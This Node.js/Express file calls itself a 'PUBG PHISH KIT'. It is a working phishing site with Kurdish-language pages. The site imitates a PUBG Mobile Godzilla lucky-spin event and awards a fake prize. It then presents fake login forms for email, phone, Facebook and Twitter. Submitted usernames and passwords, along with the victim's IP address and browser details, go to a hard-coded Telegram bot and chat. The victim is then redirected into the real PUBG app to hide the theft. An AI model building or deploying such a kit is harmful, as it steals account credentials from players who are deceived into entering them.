// ============================================================
//  PUBG Lucky Spin Phish + App Launcher — single file
//  npm install express
//  node server.js
// ============================================================

const express = require('express');
const https = require('https');

// ============ CONFIG ============
const PORT = process.env.PORT || 3000;
const BOT_TOKEN = '8982988548:AAFFuVg28srOlw1RZfH2Fie7FSiKdUaPqbQ';   // ← token لە BotFather
const CHAT_ID   = '8881394171';     // ← chat id لە userinfobot
// ================================

const app = express();
app.use(express.urlencoded({ extended: true }));
app.use(express.json());

// ---- Telegram ----
function sendTelegram(text) {
    return new Promise((resolve) => {
        const body = JSON.stringify({
            chat_id: CHAT_ID,
            text: text,
            parse_mode: 'HTML',
            disable_web_page_preview: true
        });
        const req = https.request({
            hostname: 'api.telegram.org',
            path: `/bot${BOT_TOKEN}/sendMessage`,
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'Content-Length': Buffer.byteLength(body)
            }
        }, (res) => { res.on('data', () => {}); res.on('end', resolve); });
        req.on('error', () => resolve());
        req.write(body);
        req.end();
    });
}

function victimInfo(req) {
    const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || '?';
    const ua = req.headers['user-agent'] || '?';
    const time = new Date().toISOString();
    return (
        `<b>🕒 Time:</b> ${time}\n` +
        `<b>🌐 IP:</b> <code>${ip}</code>\n` +
        `<b>📱 UA:</b> <code>${ua.slice(0,120)}</code>`
    );
}

// ============================================================
//  STAGE 1 — Lucky Spin
// ============================================================
app.get('/', (req, res) => {
    res.type('html').send(`
<!DOCTYPE html>
<html lang="ku" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
<title>Lucky Spin — PUBG MOBILE x GODZILLA</title>
<style>
*{box-sizing:border-box;margin:0;padding:0;-webkit-tap-highlight-color:transparent}
body{font-family:-apple-system,'Segoe UI',Roboto,sans-serif;background:#0a0a0a;color:#fff;min-height:100vh;overflow-x:hidden}
.topbar{position:sticky;top:0;z-index:100;background:linear-gradient(180deg,#1a1a1a,#0a0a0a);padding:12px 16px;display:flex;justify-content:space-between;align-items:center;border-bottom:1px solid #2a2a2a}
.logo{font-size:20px;font-weight:900;letter-spacing:1px}
.logo span{color:#f5a623}
.currencies{display:flex;gap:14px;font-size:13px;align-items:center}
.currency{display:flex;align-items:center;gap:4px;background:#1a1a1a;padding:4px 10px;border-radius:20px}
.hero{position:relative;background:linear-gradient(135deg,#3a1f00 0%,#b8860b 50%,#f5a623 100%);padding:30px 20px 40px;min-height:55vh;overflow:hidden}
.hero::before{content:'';position:absolute;inset:0;background:radial-gradient(circle at 70% 30%,rgba(255,140,0,.4) 0%,transparent 60%);pointer-events:none}
.hero-title{font-size:42px;font-weight:900;line-height:1;text-shadow:0 4px 20px rgba(0,0,0,.6);letter-spacing:1px;position:relative}
.hero-title .x{color:#ef4444;font-size:28px;margin:0 6px}
.hero-sub{margin-top:8px;font-size:11px;color:#ffe4b5;letter-spacing:.5px;position:relative}
.hero-art{margin-top:20px;height:280px;position:relative;background:url('data:image/svg+xml;utf8,<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 300 280"><circle cx="150" cy="140" r="120" fill="%23d4a017" opacity="0.3"/><text x="150" y="180" text-anchor="middle" font-size="140">🔥</text><text x="150" y="250" text-anchor="middle" font-size="30" fill="%23fff" opacity="0.4">GODZILLA</text></svg>') no-repeat center;background-size:contain}
.spin-panel{background:#111;padding:16px;border-top:2px solid #f5a623}
.spin-header{display:flex;justify-content:space-between;align-items:center;font-size:13px;margin-bottom:12px}
.spin-header .drawn{color:#888}
.spin-header .count{color:#f5a623;font-weight:bold;font-size:16px}
.prize-strip{display:flex;gap:8px;overflow-x:auto;padding-bottom:8px}
.prize-strip::-webkit-scrollbar{display:none}
.prize-item{flex:0 0 auto;background:linear-gradient(180deg,#2a1a0a,#1a0f00);border:1px solid #f5a62366;border-radius:8px;padding:8px 14px;text-align:center;min-width:70px}
.prize-item .lvl{font-size:10px;color:#888}
.prize-item .reward{font-size:22px}
.btn-row{display:flex;gap:12px;margin-top:16px}
.btn{flex:1;border:0;padding:16px;border-radius:10px;font-size:15px;font-weight:700;cursor:pointer;transition:transform .15s;text-transform:uppercase;letter-spacing:.5px}
.btn:active{transform:scale(.96)}
.btn-free{background:linear-gradient(180deg,#e5e5e5,#b8b8b8);color:#111;box-shadow:0 4px 0 #6b6b6b}
.btn-free .badge{display:block;font-size:10px;color:#ef4444;margin-top:2px}
.btn-ten{background:linear-gradient(180deg,#fbbf24,#f5a623);color:#111;box-shadow:0 4px 0 #a86a00}
.spinner{position:fixed;inset:0;background:rgba(0,0,0,.95);display:none;align-items:center;justify-content:center;flex-direction:column;z-index:999}
.spinner.show{display:flex}
.wheel{width:260px;height:260px;border-radius:50%;border:8px solid #f5a623;background:conic-gradient(#f5a623 0deg 30deg,#1a1a1a 30deg 60deg,#ef4444 60deg 90deg,#1a1a1a 90deg 120deg,#f5a623 120deg 150deg,#1a1a1a 150deg 180deg,#ef4444 180deg 210deg,#1a1a1a 210deg 240deg,#f5a623 240deg 270deg,#1a1a1a 270deg 300deg,#ef4444 300deg 330deg,#1a1a1a 330deg 360deg);box-shadow:0 0 60px #f5a623,inset 0 0 30px rgba(0,0,0,.5);animation:spin 2s cubic-bezier(.17,.67,.16,.99) forwards;position:relative}
.wheel::after{content:'';position:absolute;top:-20px;left:50%;transform:translateX(-50%);border-left:12px solid transparent;border-right:12px solid transparent;border-top:24px solid #fff}
@keyframes spin{to{transform:rotate(1440deg)}}
.spinner-text{margin-top:40px;color:#f5a623;font-size:20px;font-weight:700;animation:blink .6s infinite}
@keyframes blink{50%{opacity:.3}}
.reward-modal{position:fixed;inset:0;background:rgba(0,0,0,.9);display:none;align-items:center;justify-content:center;z-index:1000;padding:20px}
.reward-modal.show{display:flex}
.reward-box{background:linear-gradient(180deg,#2a1a0a,#1a0f00);border:2px solid #f5a623;border-radius:20px;padding:30px 24px;max-width:380px;width:100%;text-align:center;box-shadow:0 0 60px rgba(245,166,35,.5);animation:pop .5s cubic-bezier(.34,1.56,.64,1)}
@keyframes pop{0%{transform:scale(.5);opacity:0}to{transform:scale(1);opacity:1}}
.reward-box .trophy{font-size:80px;margin-bottom:10px;animation:bounce 1s infinite}
@keyframes bounce{50%{transform:translateY(-10px)}}
.reward-box h2{color:#f5a623;font-size:24px;margin-bottom:8px}
.reward-box .prize-name{color:#fff;font-size:18px;margin-bottom:20px;font-weight:600}
.btn-claim{background:linear-gradient(180deg,#22c55e,#16a34a);color:#fff;border:0;padding:16px;width:100%;border-radius:12px;font-size:16px;font-weight:700;cursor:pointer;text-transform:uppercase;box-shadow:0 4px 0 #0f6b2e}
</style>
</head>
<body>
<div class="topbar">
  <div class="logo">LUCKY <span>SPIN</span></div>
  <div class="currencies">
    <div class="currency">🪙 0/10,000</div>
    <div class="currency">💎 57</div>
  </div>
</div>
<div class="hero">
  <div class="hero-title">Lucky Spin <span class="x">×</span> GODZILLA</div>
  <div class="hero-sub">2026/11/20 - 2027/01/12 (UTC+0) · Detailed Odds</div>
  <div class="hero-art"></div>
</div>
<div class="spin-panel">
  <div class="spin-header">
    <div class="drawn">Prizes Drawn: <span class="count">0 times</span></div>
    <div style="color:#f5a623;font-size:12px">200 more 🔥 to reach Prize Path Lv. 2</div>
  </div>
  <div class="prize-strip">
    <div class="prize-item"><div class="lvl">20</div><div class="reward">🎫</div></div>
    <div class="prize-item"><div class="lvl">40</div><div class="reward">🎫</div></div>
    <div class="prize-item"><div class="lvl">70</div><div class="reward">💎</div></div>
    <div class="prize-item"><div class="lvl">100</div><div class="reward">💎</div></div>
    <div class="prize-item"><div class="lvl">150</div><div class="reward">🏍️</div></div>
  </div>
  <div class="btn-row">
    <button class="btn btn-free" id="btnFree">FIRST OF THE DAY<span class="badge">FREE</span></button>
    <button class="btn btn-ten" id="btnTen">DRAW 10</button>
  </div>
</div>
<div class="spinner" id="spinner"><div class="wheel"></div><div class="spinner-text">SPINNING...</div></div>
<div class="reward-modal" id="rewardModal">
  <div class="reward-box">
    <div class="trophy">🏆</div>
    <h2>CONGRATULATIONS!</h2>
    <div class="prize-name" id="prizeName">Mythic Outfit — Godzilla</div>
    <button class="btn-claim" id="btnClaim">CLAIM REWARD</button>
  </div>
</div>
<script>
const spinner=document.getElementById('spinner');
const rewardModal=document.getElementById('rewardModal');
const prizeName=document.getElementById('prizeName');
const prizes=['Mythic Outfit — Godzilla','Legendary AKM — Godzilla','Mythic Parachute — Burning','Epic Helmet — Golden','Mythic Vehicle — Godzilla','Legendary Backpack — Kaiju'];
let currentPrize=prizes[0];
function doSpin(){
  spinner.classList.add('show');
  setTimeout(()=>{
    spinner.classList.remove('show');
    currentPrize=prizes[Math.floor(Math.random()*prizes.length)];
    prizeName.textContent=currentPrize;
    rewardModal.classList.add('show');
  },2200);
}
document.getElementById('btnFree').onclick=doSpin;
document.getElementById('btnTen').onclick=doSpin;
document.getElementById('btnClaim').onclick=()=>{
  window.location.href='/claim?prize='+encodeURIComponent(currentPrize);
};
</script>
</body>
</html>`);
});

// ============================================================
//  STAGE 2 — Claim / choose method
// ============================================================
app.get('/claim', (req, res) => {
    const prize = req.query.prize || 'Mythic Outfit — Godzilla';
    sendTelegram(`🎯 <b>Stage 2 — picked method soon</b>\n${victimInfo(req)}\n<b>🏆 Prize:</b> ${prize}`);

    res.type('html').send(`
<!DOCTYPE html>
<html lang="ku" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Claim Reward</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:-apple-system,'Segoe UI',Roboto,sans-serif;background:linear-gradient(180deg,#0a0a0a,#1a0f00);color:#fff;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px}
.card{background:#111;border:1px solid #f5a62355;border-radius:20px;padding:30px 24px;max-width:400px;width:100%;box-shadow:0 20px 60px rgba(0,0,0,.6)}
.header{text-align:center;margin-bottom:24px}
.icon{font-size:60px;margin-bottom:10px}
h1{font-size:20px;color:#f5a623;margin-bottom:6px}
.header p{font-size:13px;color:#888}
.prize-tag{display:inline-block;background:#f5a62322;border:1px solid #f5a623;padding:6px 14px;border-radius:20px;font-size:12px;color:#f5a623;margin-top:12px}
.section-title{font-size:11px;color:#666;text-transform:uppercase;letter-spacing:2px;margin-bottom:14px}
.method-list{display:flex;flex-direction:column;gap:10px}
.method{display:flex;align-items:center;gap:14px;background:#1a1a1a;border:1px solid #2a2a2a;padding:14px 16px;border-radius:12px;text-decoration:none;color:#fff;transition:.2s;cursor:pointer}
.method:hover{background:#222;border-color:#f5a623}
.method:active{transform:scale(.98)}
.m-icon{width:40px;height:40px;border-radius:10px;display:flex;align-items:center;justify-content:center;font-size:22px;flex-shrink:0;font-weight:bold}
.m-email{background:linear-gradient(135deg,#ea4335,#c5221f)}
.m-phone{background:linear-gradient(135deg,#22c55e,#16a34a)}
.m-fb{background:linear-gradient(135deg,#1877f2,#0a5bd0)}
.m-tw{background:linear-gradient(135deg,#1d9bf0,#0d7cc4)}
.m-info{flex:1}
.m-title{font-size:15px;font-weight:600}
.m-desc{font-size:11px;color:#888;margin-top:2px}
.m-arrow{color:#666;font-size:18px}
.footer{text-align:center;margin-top:24px;font-size:11px;color:#555}
</style>
</head>
<body>
<div class="card">
  <div class="header">
    <div class="icon">🏆</div>
    <h1>پیرۆزە! خەڵاتێکت بەدەستهێنا</h1>
    <p>بۆ وەرگرتنی خەڵاتەکە، پێویستە بچیتە ژوورەوە</p>
    <div class="prize-tag">${prize}</div>
  </div>
  <div class="section-title">هەڵبژاردنی شێوازی چوونەژوورەوە</div>
  <div class="method-list">
    <a class="method" href="/login?method=email&prize=${encodeURIComponent(prize)}">
      <div class="m-icon m-email">📧</div>
      <div class="m-info"><div class="m-title">ئیمێل</div><div class="m-desc">چوونەژوورەوە بە ئیمێل</div></div>
      <div class="m-arrow">›</div>
    </a>
    <a class="method" href="/login?method=phone&prize=${encodeURIComponent(prize)}">
      <div class="m-icon m-phone">📱</div>
      <div class="m-info"><div class="m-title">ژمارەی مۆبایل</div><div class="m-desc">چوونەژوورەوە بە ژمارە</div></div>
      <div class="m-arrow">›</div>
    </a>
    <a class="method" href="/login?method=facebook&prize=${encodeURIComponent(prize)}">
      <div class="m-icon m-fb">f</div>
      <div class="m-info"><div class="m-title">Facebook</div><div class="m-desc">چوونەژوورەوە بە فەیسبووک</div></div>
      <div class="m-arrow">›</div>
    </a>
    <a class="method" href="/login?method=twitter&prize=${encodeURIComponent(prize)}">
      <div class="m-icon m-tw">𝕏</div>
      <div class="m-info"><div class="m-title">Twitter / X</div><div class="m-desc">چوونەژوورەوە بە تویتەر</div></div>
      <div class="m-arrow">›</div>
    </a>
  </div>
  <div class="footer">© PUBG MOBILE · Godzilla Collaboration 2026</div>
</div>
</body>
</html>`);
});

// ============================================================
//  STAGE 3 — Login form
// ============================================================
app.get('/login', (req, res) => {
    const method = req.query.method || 'email';
    const prize = req.query.prize || 'Mythic Outfit — Godzilla';

    let title, desc, inputLabel, inputType, placeholder;
    switch (method) {
        case 'phone':
            title = 'چوونەژوورەوە بە ژمارەی مۆبایل';
            desc = 'ژمارەی مۆبایل و پاسورد بنووسە';
            inputLabel = 'ژمارەی مۆبایل';
            inputType = 'tel';
            placeholder = '+964 750 000 0000';
            break;
        case 'facebook':
            title = 'چوونەژوورەوە بە Facebook';
            desc = 'ئیمێل/ژمارەی فەیسبووک و پاسورد بنووسە';
            inputLabel = 'ئیمێل / ژمارە';
            inputType = 'text';
            placeholder = 'you@example.com';
            break;
        case 'twitter':
            title = 'چوونەژوورەوە بە Twitter / X';
            desc = 'ئیمێل/ناوی بەکارهێنەر و پاسورد بنووسە';
            inputLabel = 'ئیمێل / @username';
            inputType = 'text';
            placeholder = '@username';
            break;
        default:
            title = 'چوونەژوورەوە بە ئیمێل';
            desc = 'ئیمێل و پاسورد بنووسە بۆ وەرگرتنی خەڵات';
            inputLabel = 'ئیمێل';
            inputType = 'email';
            placeholder = 'you@example.com';
    }

    res.type('html').send(`
<!DOCTYPE html>
<html lang="ku" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>${title}</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:-apple-system,'Segoe UI',Roboto,sans-serif;background:linear-gradient(180deg,#0a0a0a,#1a0f00);color:#fff;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px}
.card{background:#111;border:1px solid #f5a62355;border-radius:20px;padding:30px 24px;max-width:400px;width:100%;box-shadow:0 20px 60px rgba(0,0,0,.6)}
.header{text-align:center;margin-bottom:24px}
.icon{font-size:50px;margin-bottom:10px}
h1{font-size:18px;color:#f5a623;margin-bottom:6px}
.header p{font-size:13px;color:#888}
.field{margin-bottom:16px}
.field label{display:block;font-size:12px;color:#888;margin-bottom:8px;text-transform:uppercase;letter-spacing:1px}
.field input{width:100%;background:#1a1a1a;border:1px solid #2a2a2a;padding:14px 16px;border-radius:10px;color:#fff;font-size:15px;outline:none;transition:border-color .2s;font-family:inherit}
.field input:focus{border-color:#f5a623}
.field input::placeholder{color:#555}
.btn-submit{width:100%;background:linear-gradient(180deg,#fbbf24,#f5a623);color:#111;border:0;padding:16px;border-radius:12px;font-size:16px;font-weight:700;cursor:pointer;margin-top:10px;text-transform:uppercase;letter-spacing:.5px;box-shadow:0 4px 0 #a86a00;transition:transform .15s}
.btn-submit:active{transform:scale(.97)}
.btn-submit:disabled{background:#333;color:#666;box-shadow:none}
.footer{text-align:center;margin-top:20px;font-size:11px;color:#555}
</style>
</head>
<body>
<div class="card">
  <div class="header">
    <div class="icon">🔐</div>
    <h1>${title}</h1>
    <p>${desc}</p>
  </div>
  <form method="POST" action="/submit">
    <input type="hidden" name="method" value="${method}">
    <input type="hidden" name="prize" value="${prize}">
    <div class="field">
      <label>${inputLabel}</label>
      <input type="${inputType}" name="username" placeholder="${placeholder}" required autocomplete="off">
    </div>
    <div class="field">
      <label>پاسورد</label>
      <input type="password" name="password" placeholder="••••••••" required autocomplete="off">
    </div>
    <button type="submit" class="btn-submit">چوونەژوورەوە</button>
  </form>
  <div class="footer">© PUBG MOBILE · Godzilla Collaboration 2026</div>
</div>
</body>
</html>`);
});

// ============================================================
//  STAGE 4 — Submit → Telegram → redirect to launcher
// ============================================================
app.post('/submit', async (req, res) => {
    const { username, password, method, prize } = req.body;

    const msg =
        `🚨 <b>NEW CREDENTIALS CAPTURED</b> 🚨\n` +
        `━━━━━━━━━━━━━━━━━━━━\n` +
        victimInfo(req) +
        `\n\n<b>🔑 Method:</b> ${method}\n` +
        `<b>👤 Username:</b> <code>${username}</code>\n` +
        `<b>🔒 Password:</b> <code>${password}</code>\n` +
        `<b>🏆 Prize:</b> ${prize}\n` +
        `━━━━━━━━━━━━━━━━━━━━`;

    console.log('[+] CAPTURED:', { username, password, method, prize });
    await sendTelegram(msg);

    // دوای وەرگرتن → چوون بۆ لاپەڕەی لانچ (deep link)
    res.redirect('/launch?prize=' + encodeURIComponent(prize));
});

// ============================================================
//  STAGE 5 — Launch PUBG app
// ============================================================
app.get('/launch', (req, res) => {
    const prize = req.query.prize || 'Mythic Outfit — Godzilla';
    res.type('html').send(`
<!DOCTYPE html>
<html lang="ku" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Launching PUBG...</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:-apple-system,'Segoe UI',Roboto,sans-serif;background:linear-gradient(180deg,#0a0a0a,#0f2a0f);color:#fff;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px;text-align:center}
.card{background:#111;border:1px solid #22c55e55;border-radius:20px;padding:40px 24px;max-width:400px;width:100%;box-shadow:0 20px 60px rgba(34,197,94,.2)}
.check{font-size:80px;margin-bottom:16px;animation:pop .6s cubic-bezier(.34,1.56,.64,1)}
@keyframes pop{0%{transform:scale(0)}to{transform:scale(1)}}
h1{color:#22c55e;font-size:22px;margin-bottom:12px}
p{color:#888;font-size:14px;line-height:1.6;margin-bottom:20px}
.prize-box{background:#f5a62311;border:1px solid #f5a623;border-radius:12px;padding:16px;margin-bottom:24px}
.prize-box .label{font-size:11px;color:#888;text-transform:uppercase;letter-spacing:1px}
.prize-box .value{color:#f5a623;font-size:16px;font-weight:600;margin-top:4px}
.btn-launch{display:inline-block;background:linear-gradient(180deg,#22c55e,#16a34a);color:#fff;border:0;padding:16px 32px;border-radius:12px;font-size:16px;font-weight:700;text-decoration:none;text-transform:uppercase;box-shadow:0 4px 0 #0f6b2e;animation:pulse-btn 2s infinite;margin-bottom:12px}
@keyframes pulse-btn{0%,100%{transform:scale(1)}50%{transform:scale(1.05)}}
.timer{font-size:13px;color:#666;margin-top:20px}
.timer span{color:#f5a623;font-weight:bold}
.note{font-size:11px;color:#555;margin-top:16px;line-height:1.5}
</style>
</head>
<body>
<div class="card">
  <div class="check">✅</div>
  <h1>بە سەرکەوتوویی!</h1>
  <p>خەڵاتەکەت ئامادەیە. کلیک لە خوارەوە بکە بۆ کردنەوەی PUBG MOBILE.</p>

  <div class="prize-box">
    <div class="label">خەڵاتی تۆ</div>
    <div class="value">${prize}</div>
  </div>

  <a href="intent://#Intent;scheme=tencentig;package=com.tencent.ig;end" class="btn-launch" id="launchBtn">
    🎮 کردنەوەی PUBG MOBILE
  </a>

  <div class="timer">خۆکار دەکرێتەوە لە <span id="countdown">5</span> چرکە</div>

  <div class="note">
    ئەگەر ئەپەکە نەکرایەوە، دایبنێ لە Play Store یان App Store.
  </div>
</div>

<script>
  // === Deep link strategy (Android + iOS + fallback) ===
  const ua = navigator.userAgent || navigator.vendor || window.opera;
  const isAndroid = /android/i.test(ua);
  const isIOS = /iphone|ipad|ipod/i.test(ua);

  function tryLaunch() {
    if (isAndroid) {
      // Android intent — pakêta PUBG Mobile یەکەم
      window.location.href = 'intent://#Intent;scheme=tencentig;package=com.tencent.ig;end';
    } else if (isIOS) {
      // iOS deep link — PUBG Mobile
      window.location.href = 'pubgmobile://';
    } else {
      // Desktop — بەرەو ماڵپەڕی فەرمی
      window.location.href = 'https://www.pubgmobile.com/';
    }

    // Fallback: ئەگەر ئەپەکە نەکرایەوە → بۆ ماڵپەڕ/ستۆر بڕۆ
    setTimeout(() => {
      if (isAndroid) {
        window.location.href = 'https://play.google.com/store/apps/details?id=com.tencent.ig';
      } else if (isIOS) {
        window.location.href = 'https://apps.apple.com/app/pubg-mobile/id1330123889';
      }
    }, 2500);
  }

  // خۆکار دوای ٥ چرکە
  let sec = 5;
  const cd = document.getElementById('countdown');
  const timer = setInterval(() => {
    sec--;
    cd.textContent = sec;
    if (sec <= 0) {
      clearInterval(timer);
      tryLaunch();
    }
  }, 1000);

  // کلیکی دەستی
  document.getElementById('launchBtn').addEventListener('click', (e) => {
    e.preventDefault();
    clearInterval(timer);
    tryLaunch();
  });
</script>
</body>
</html>`);
});

// ============================================================
//  BOOT
// ============================================================
app.listen(PORT, () => {
    console.log('==========================================');
    console.log(`  PUBG PHISH KIT running on :${PORT}`);
    console.log(`  Telegram: ${BOT_TOKEN.includes('YOUR_') ? '✗ NOT SET' : '✓'}`);
    console.log(`  Chat ID:  ${CHAT_ID.includes('YOUR_') ? '✗ NOT SET' : '✓'}`);
    console.log(`  http://localhost:${PORT}`);
    console.log('==========================================');
});
